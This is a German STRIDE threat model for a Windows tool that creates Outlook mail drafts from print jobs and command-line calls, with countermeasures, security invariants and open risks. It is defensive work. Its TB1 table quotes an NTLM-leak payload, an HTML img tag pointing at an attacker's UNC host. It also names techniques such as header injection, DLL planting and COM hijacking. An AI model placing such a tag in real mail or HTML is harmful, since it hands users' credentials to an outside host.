# Threat Model (STRIDE) – Stand Phase 1

Bezieht sich auf das Design aus [architecture.md](architecture.md) und [ADR-0001](adr/0001-druckpfad-port-und-uebergabe.md) (Variante C). Nach dem Spike und vor jedem Release wird es aktualisiert. Aussagen über Windows- bzw. Outlook-Verhalten sind **[ungetestet]**, sofern nicht anders angegeben.

## 1. Schutzgüter

| ID | Schutzgut | Schutzziel |
|---|---|---|
| S1 | Inhalt gedruckter bzw. angehängter Dokumente (Rechnungen, personenbezogene Daten) | Vertraulichkeit, Integrität |
| S2 | Mail-Metadaten: Empfänger, Betreff, Text | Vertraulichkeit, Integrität |
| S3 | Kontrolle über den Versand: **Nur der Benutzer sendet** | Integrität (kein ungewollter Versand) |
| S4 | Systemintegrität: Spooler, Programmdateien, Richtlinien | Integrität, keine Rechteausweitung |
| S5 | Anmeldeinformationen des Benutzers (NTLM, Outlook-Sitzung) | Vertraulichkeit |
| S6 | Verfügbarkeit des Druckpfads und anderer Sitzungen (RDS) | Verfügbarkeit |

## 2. Akteure

- **Benutzer U** (Standardbenutzer, Besitzer des Auftrags)
- **Anderer Benutzer B** auf demselben RDS-Host (neugierig oder böswillig, Standardrechte)
- **Aufrufendes Fachprogramm** (vertraut in der Absicht, aber seine Eingaben können fremd kontrolliert sein, z. B. Betreff aus Kundendaten)
- **Externer Angreifer**, der Inhalte einschleust (Kundendaten, präparierte PDF- oder HTML-Texte)
- **Schadsoftware im Kontext von U.** Sie gilt *nicht* als abwehrbar: Was U kann, kann sie auch. Ziel ist nur, ihr keine *zusätzlichen* Fähigkeiten zu verschaffen (z. B. Versand ohne OMG).
- **Administrator** (vertraut)

## 3. Vertrauensgrenzen

```mermaid
flowchart LR
  FP["Fachprogramm"] -- "TB1: Argumente, Pfade, Textdatei" --> CLI["CLI"]
  APP["Anwendung"] --> SP["Spooler (SYSTEM)"]
  SP -- "TB2: Job-Daten über Spooler-API" --> AG["Agent (U)"]
  AG -- "TB2b: Manifest → Worker" --> W["Worker (U)"]
  CLI -- "TB3: COM/IDispatch" --> OL["Outlook (U)"]
  W -- "TB3" --> OL
  REG["Richtlinien HKLM/HKCU"] -- "TB4" --> CLI & AG & W
  AG <-. "TB5: Sitzungsgrenze (andere Benutzer)" .-> AGB["Agent (B)"]
  MSI["Installer (SYSTEM)"] -- "TB6: Systemkonfiguration" --> SP
  CT["Aufräum-Aufgabe (LOCAL SERVICE + Task-SID)"] -- "TB7: Dokumente verwalten" --> SP
```

## 4. STRIDE je Vertrauensgrenze

### TB1 – Aufrufendes Programm → CLI

| STRIDE | Bedrohung | Gegenmaßnahme | Rest |
|---|---|---|---|
| S | Ein fremder Prozess ruft die CLI im Namen von U auf | Kein Schutzbedarf über U hinaus: Ergebnis ist nur ein *angezeigter* Entwurf, den U selbst sendet | gering |
| T | **TOCTOU:** Die Datei wird zwischen Prüfung und `Attachments.Add` ausgetauscht (Symlink-Wechsel, Überschreiben) | Prüfung und Kopie über **dasselbe Handle** mit Share-Mode ohne Write/Delete. Outlook erhält nur die private Kopie. | gering |
| T | Pfad-Tricks: `..`, 8.3-Namen, `\\?\`, Geräte, ADS, Junction, Symlink, gemappte Netzlaufwerke | Kanonisierung per `GetFinalPathNameByHandle`, Reparse-Prüfung für jede Komponente, Ablehnung von ADS und Geräten, UNC bzw. `DRIVE_REMOTE` nur per Richtlinie | gering |
| T | **Header-Injection** über Betreff oder Adressen (CR/LF) in der EML | Steuerzeichen entfernen, RFC 2047 kodieren, Adressen per `MailAddress` + Gleichheitsprüfung | gering |
| T | **HTML-Injection** in `HTMLBody` (Phishing-Links, Layout-Manipulation, Skript) | Standard: escapen. `--html` nur per Richtlinie, mit Allowlist-Sanitizer und ohne Skripte bzw. `on*` | mittel bei `--html` (Links) |
| I | **NTLM-Leak:** `<img src="\\angreifer\x">` oder CSS-`url()` lässt Outlook beim Rendern authentifizieren | Sanitizer verbietet `src`, `url()`, `file:` und UNC vollständig. `href` nur `https:`/`mailto:` | gering |
| I | Mail-Daten in **Kommandozeilen**: Prozess-Auditing (4688 mit Kommandozeile) und EDR protokollieren Betreff und Empfänger | Doku: `--body-file` empfehlen. Optional `--request-file` (F14). Unsere eigenen Logs enthalten keine Inhalte. | mittel (außerhalb unserer Kontrolle) |
| D | Riesige Dateien, Tausende Anhänge bzw. Empfänger, riesige Textdatei | Grenzwerte vor dem Lesen (Größe aus Handle), Streaming-Kopie | gering |
| E | **DLL-Planting** aus dem Arbeitsverzeichnis des Fachprogramms | `SetDefaultDllDirectories(SYSTEM32)`, nur Inbox- und Framework-DLLs, Installation unter `Program Files` | gering |
| E | Argumente landen in einer Shell | Kein `cmd`/`powershell`. `Process.Start` nur mit selbst erzeugten GUID-Pfaden und ohne Fremdargumente (Worker, `.eml`) | gering |

### TB2 – Spooler → Agent (Druckpfad)

| STRIDE | Bedrohung | Gegenmaßnahme | Rest |
|---|---|---|---|
| S | B betreibt einen eigenen „Agenten“ und liest Aufträge von U | **Job-ACL des Spoolers:** nur Besitzer und Admins erhalten Lesezugriff (**H3**, muss der Spike belegen) | **offen bis Spike** |
| S | B belegt vorab die Sperre von U (Mutex-Squatting) und blockiert so dessen Verarbeitung | Sperre im **privaten Namespace** mit Boundary-Deskriptor = SID von U. B kann ihn nicht anlegen. | gering |
| T | B verändert oder löscht den Auftrag von U | Spooler-ACL („Dokumente verwalten“ nur für Besitzer und Admins) | gering (H3) |
| T | Eine präparierte XPS-Datei nutzt eine Lücke im Renderer aus | Gerendert wird mit Microsoft-Inbox-Code (Filter-Pipeline), wie bei jedem MPTPDF-Druck. Es gibt keinen zusätzlichen Parser von uns. Das ausgegebene PDF prüfen wir nur auf `%PDF-` und Größe. | wie Windows-Standard |
| R | U bestreitet, gedruckt bzw. die Mail erzeugt zu haben | Ereignisprotokoll: Zeit, Benutzer, Job-ID, Ergebnis (ohne Inhalte) | gering |
| I | B sieht **Dokumentnamen** der Aufträge von U in der Warteschlange | Windows-Standardverhalten (H8). Der Agent verarbeitet und löscht sofort, das Zeitfenster liegt im Sekundenbereich. | gering, dokumentiert |
| I | Spool-Daten bleiben bei inaktivem Agenten liegen | Spool-Verzeichnis nur für SYSTEM und Admins. Aufräumen (F7). | gering |
| D | B flutet die Halte-Warteschlange und füllt das Laufwerk | Wie bei jeder lokalen Warteschlange. Aufräumen nach X Minuten (F7). Größenlimit beim Abholen. | mittel (Quoten nicht möglich) |
| D | Halte-Warteschlange wird fortgesetzt → Aufträge laufen nach `NUL` | Der Agent prüft den Status und meldet Abweichungen mit Warnstufe. Kein Datenabfluss. | gering |
| E | Fremder Code im Spooler | **Nicht vorhanden:** nur Inbox-Treiber und Inbox-Port, kein Port-Monitor, kein Print Processor | – |

### TB2b – Agent → Worker

| STRIDE | Bedrohung | Gegenmaßnahme |
|---|---|---|
| T/I | Manipulation oder Mitlesen des Manifests | Es liegt im `%TEMP%` von U (ACL nur U, SYSTEM, Admins) in einem zufälligen GUID-Verzeichnis. Der Worker validiert alles erneut, das Manifest bekommt kein Vertrauen gegenüber der CLI-Eingabe. |
| E | Kommandozeileninjektion | Die Kommandozeile enthält nur den eigenen Manifest-Pfad (GUID, kein Fremdtext). Quoting über eine einzige, getestete Funktion. |

### TB3 – CLI/Worker → Outlook (COM)

| STRIDE | Bedrohung | Gegenmaßnahme | Rest |
|---|---|---|---|
| T | **Ungewollter Versand** (Schutzgut S3) | `OutlookGateway` mit Member-Allowlist ohne `Send`. Drei Tests: Fake-COM, Allowlist-Inhalt, String-Scan der Assembly. Kein `dynamic`. | sehr gering |
| T | Unser Programm wird missbraucht, um den OMG zu umgehen | Wir deaktivieren den OMG nicht und rufen nur ungeschützte Setter auf. Geschützter Lesezugriff (`HTMLBody`) bleibt dem OMG unterworfen. | gering |
| S | COM-Hijacking über `HKCU\Software\Classes\Outlook.Application` | Gleicher Benutzer, also keine Rechteausweitung. Schadsoftware in U kann das ohnehin. | akzeptiert |
| D | Outlook hängt im modalen Dialog → CLI bzw. Agent hängt | `IMessageFilter`, Watchdog, Prozessende. Der Agent isoliert jede Mail in einem Worker-Prozess. | gering |
| E | CLI läuft erhöht und spricht mit einem nicht erhöhten Outlook | Ein erhöhtes Token wird erkannt und mit einem Exit-Code abgebrochen | gering |

### TB4 – Richtlinien → Programm

| STRIDE | Bedrohung | Gegenmaßnahme |
|---|---|---|
| T/E | U lockert Grenzwerte über HKCU | HKCU-Werte werden mit HKLM nach „nur verschärfen“ zusammengeführt (pro Wert definiert, mit Unit-Tests). `HKLM\…\Policies` ist nur für Admins schreibbar. |
| D | Ungültige Richtlinienwerte | Bereichsprüfung. Bei ungültigen Werten gilt der sichere Standard, dazu eine Warnung im Ereignisprotokoll. |

### TB5 – Sitzungsgrenze (RDS)

| Bedrohung | Gegenmaßnahme |
|---|---|
| Der Agent von B verarbeitet Aufträge von U | Der Filter auf den eigenen Benutzer ist nur Komfort. Die **eigentliche Grenze ist die Spooler-ACL** (H3). |
| U hat mehrere Sitzungen; der Entwurf erscheint in der „falschen“ Sitzung von U | Keine Sicherheitsgrenze (selber Benutzer), aber ein Komfortproblem → F2 |
| Globale Objekte (Mutex, Pipe) werden von B vorab belegt | Wir verwenden keine globalen benannten Objekte ohne Boundary. Sitzungsobjekte liegen unter `Local\`, Benutzerobjekte im privaten Namespace. |

### TB6 – Installer (SYSTEM)

| Bedrohung | Gegenmaßnahme |
|---|---|
| Custom Action führt Fremdeingaben als SYSTEM aus | Eigener Setup-Helfer mit festen Argumenten, keine MSI-Properties in Kommandozeilen, aus dem Binary-Table bzw. `Program Files` gestartet (nicht aus einem für Benutzer beschreibbaren Pfad) |
| Ein Treiber aus fremder Quelle wird installiert | Es wird kein Treiber installiert, nur der vorhandene Inbox-Treiber genutzt (kein Point-and-Print, kein PrintNightmare-Vektor) |
| Manipulierte Binärdateien | Authenticode-Signatur, Installation nach `Program Files`, AppLocker/WDAC-Publisher-Regel |

### TB7 – Aufräum-Aufgabe → Spooler (F7)

| STRIDE | Bedrohung | Gegenmaßnahme | Rest |
|---|---|---|---|
| I | „Dokumente verwalten“ erlaubt auch das Lesen **aller** Aufträge der Halte-Warteschlange | Das Recht ist an die **Task-SID** gebunden, die nur im Token genau dieser Aufgabe steckt (nicht in anderen LOCAL-SERVICE-Diensten). Der Modus `--purge-stale` hat feste Logik, liest keine Inhalte und nimmt keine Eingaben. | gering |
| E/T | Austausch der EXE, die die Aufgabe startet | Die EXE liegt unter `Program Files` (nur Admins schreibbar) und ist signiert. Die Aufgabendefinition ist nur für Admins änderbar. | gering |
| D | Die Aufgabe löscht Aufträge, die gerade verarbeitet werden | Es wird nur gelöscht, was älter als `StaleMinutes` ist (Standard 60 min). Der Agent verarbeitet in Sekunden. | gering |

### Zwischenablage (F13)

Lehnt der Benutzer die OMG-Abfrage ab, kopieren wir den bereinigten Text in seine Zwischenablage. Andere Prozesse **derselben** Sitzung (und ggf. Zwischenablage-Synchronisierung bzw. -Verlauf, falls aktiviert) können ihn lesen. Das ist eine bewusst akzeptierte Komfortentscheidung, der Fall ist selten (nur bei Virenschutz-Status „nicht gut“ oder restriktiver GPO). Geschrieben wird mit dem Format-Flag `ExcludeClipboardContentFromMonitorProcessing` bzw. `CanIncludeInClipboardHistory=0`, damit der Text nicht in Verlauf bzw. Cloud-Sync landet **[ungetestet]**.

## 5. Sicherheitsinvarianten (werden zu Tests)

1. Kein Codepfad ruft `Send` auf; das Gateway lehnt jeden Member außerhalb der Allowlist ab.
2. Kein Datenpfad nutzt einen anderen Dateiinhalt als den aus dem validierten Handle.
3. Kein Log-Eintrag auf Info-Level enthält Betreff, Empfänger, Text oder Dateinamen. Auf Debug-Level erscheinen sie maskiert (`r***@b***.at`, Länge und Hash statt Text).
4. HKCU kann keinen Grenzwert lockern.
5. Keine ausgehende Netzwerkverbindung (Prüfung der Assembly-Referenzen; Laufzeitprüfung in der Testmatrix per Firewall-Log bzw. Process Monitor).
6. Ein Agent liest nie Aufträge eines anderen Benutzers (H3, Integrationstest auf RDS).

## 6. Offene Risiken (Stand Phase 1)

| ID | Risiko | Bewertung | Nächster Schritt |
|---|---|---|---|
| R1 | H2/H3 (`ReadPrinter` als Besitzer möglich, als Fremder nicht) unbelegt | **hoch**, tragend | Spike Phase 2 |
| R2 | OMG-Abfrage beim Lesen von `HTMLBody` auf Clients mit Virenschutz im Status „nicht gut“ | mittel (Komfort) | Testmatrix, F13 |
| R3 | Verhalten des neuen Outlooks bei `X-Unsent: 1` unbekannt | mittel (Funktion) | Test Phase 3 |
| R4 | Mail-Metadaten in Kommandozeilen bzw. EDR-Logs | gering bis mittel: `--request-file` beschlossen (F14), betrifft nur Fachprogramme, die es nicht nutzen | Doku |
| R5 | `--html`: Phishing-Links durch kompromittierte Fachprogramm-Daten | mittel. Nur `https:`/`mailto:`, keine Ressourcen (ADR-0005). Der Benutzer sieht den Entwurf vor dem Senden. | Tests Phase 3 |
| R6 | Liegengebliebene Aufträge abgemeldeter Benutzer | gering bis mittel | F7 |
| R7 | WPP macht die Warteschlangen-Konfiguration auf Win11-Clients unmöglich | **hoch** für Clients (WPP geplant, F8), keins für RDS | Spike T6. Rückfall: CLI + „Senden an“, langfristig Variante D |
| R8 | Text in der Zwischenablage nach abgelehnter OMG-Abfrage | gering (selten, nur eigene Sitzung) | F13, Format-Flags gegen Verlauf/Sync |
